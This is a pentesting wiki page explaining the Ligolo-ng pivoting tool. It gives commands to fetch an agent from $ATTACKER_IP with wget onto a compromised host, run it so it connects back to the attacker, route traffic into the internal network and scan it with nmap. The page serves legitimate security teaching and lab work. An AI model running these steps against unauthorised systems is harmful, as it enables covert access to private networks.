---
authors: SaAby
category: infra
---
 
# 🛠️ Ligolo-ng
 
## Theory
 
Ligolo-ng is a tunneling and pivoting tool that relies on a TUN interface instead of a SOCKS proxy. Unlike traditional SOCKS-based tools, it allows direct interaction with target IP addresses, as if the attacking machine were directly connected to the remote network.
 
Instead of using SOCKS proxy or TCP/UDP forwarders, Ligolo-ng creates a userland network stack using gVisor. Communication relies on a reverse TCP or TLS connection established between an agent deployed on a compromised host and a proxy running on the attacker's machine. Packets sent to the proxy's TUN interface are translated and then transmitted to the agent's remote network, and vice versa.
 
Since any existing tool can be run directly against the target network (Nmap, Metasploit, etc.), there is no need for a SOCKS-aware client or [proxychains](socks-proxy.md#client-usage), unlike with a classic [SOCKS proxy](socks-proxy.md) setup.
 
## Practice
 
### Setup
 
Precompiled agent and proxy binaries are available on the project's releases page, for Linux, Windows and macOS: [Officials Ligolo-ng releases](https://github.com/nicocha30/ligolo-ng/releases).
 
On the proxy (attacker) side, a TUN interface has to be created before the proxy is started.
 
> [!WARNING]
> Console command names have changed several times across Ligolo-ng releases (e.g. `interface_create`, `interface_add_route`, `start`/`start_tunnel`/`tunnel_start`). The commands below match recent versions, but the proxy console's `help` command (or tab completion) should be used to confirm the exact names for the installed version.
 
::: tabs
 
== Manual (ip tuntap)
 
```bash
# Create the network interface
sudo ip tuntap add user $USER mode tun ligolo
 
# Activate the interface
sudo ip link set ligolo up
```
 
== Built-in (Ligolo-ng >= 0.6)
 
Since version 0.6, the interface can be created directly from the proxy console, without relying on `ip tuntap`.
 
```bash
ligolo-ng » interface_create --name ligolo
```
 
:::
 
> [!TIP]
> Using `$USER` instead of a hardcoded name makes the TUN interface creation more portable across hosts.
 
### Starting the proxy and the agent
 
The proxy is started on the attacker's machine. A self-signed certificate can be generated for lab environments.
 
```bash
./proxy -selfcert
```
 
The agent is then transferred to the compromised host (e.g. using `wget`, `scp`, `certutil`) and executed, it does not require administrative privileges to run.
 
```bash
wget http://$ATTACKER_IP:$PORT/agent
chmod +x agent
./agent -connect $ATTACKER_IP:$PORT
```
 
A custom TUN/TAP interface name can be specified on the agent side with the `--tun` option.
 
```bash
./agent -connect $ATTACKER_IP:$PORT --tun $INTERFACE
```
 
### Starting the tunnel and adding routes
 
Once an agent session is selected from the proxy console, the tunnel is started. Routes to the target subnet can then be declared manually, or discovered and added automatically.
 
```bash
ligolo-ng » session
ligolo-ng » start
```
 
::: tabs
 
== Manual routing
 
The route is added by hand, either from the proxy console or directly on the attacker's TUN interface.
 
```bash
ligolo-ng » interface_add_route --name $INTERFACE --route $TARGET/24
```
 
```bash
sudo ip route add $TARGET/24 dev $INTERFACE
```
 
== Automatic routing (autoroute)
 
Since version 0.8, the `autoroute` command lists the networks it detects on the agent and adds the selected routes without further interaction.
 
```bash
[Agent : $USER@$TARGET] » autoroute
```
 
:::
 
> [!NOTE]
> CIDR notation should be used when declaring routes, whichever method is used.
 
### Usage
 
Once the tunnel and the route are configured, any tool (Nmap, Metasploit, etc.) can be run directly against hosts on the target network, with no proxychains or SOCKS-aware client required.
 
```bash
nmap -sT -Pn $TARGET/24
```
 
## Resources

* [Officials Ligolo-ng releases](https://github.com/nicocha30/ligolo-ng/releases)
* [Official Ligolo-ng repository](https://github.com/nicocha30/ligolo-ng)
* [Official Ligolo-ng documentation](https://docs.ligolo.ng/)
 
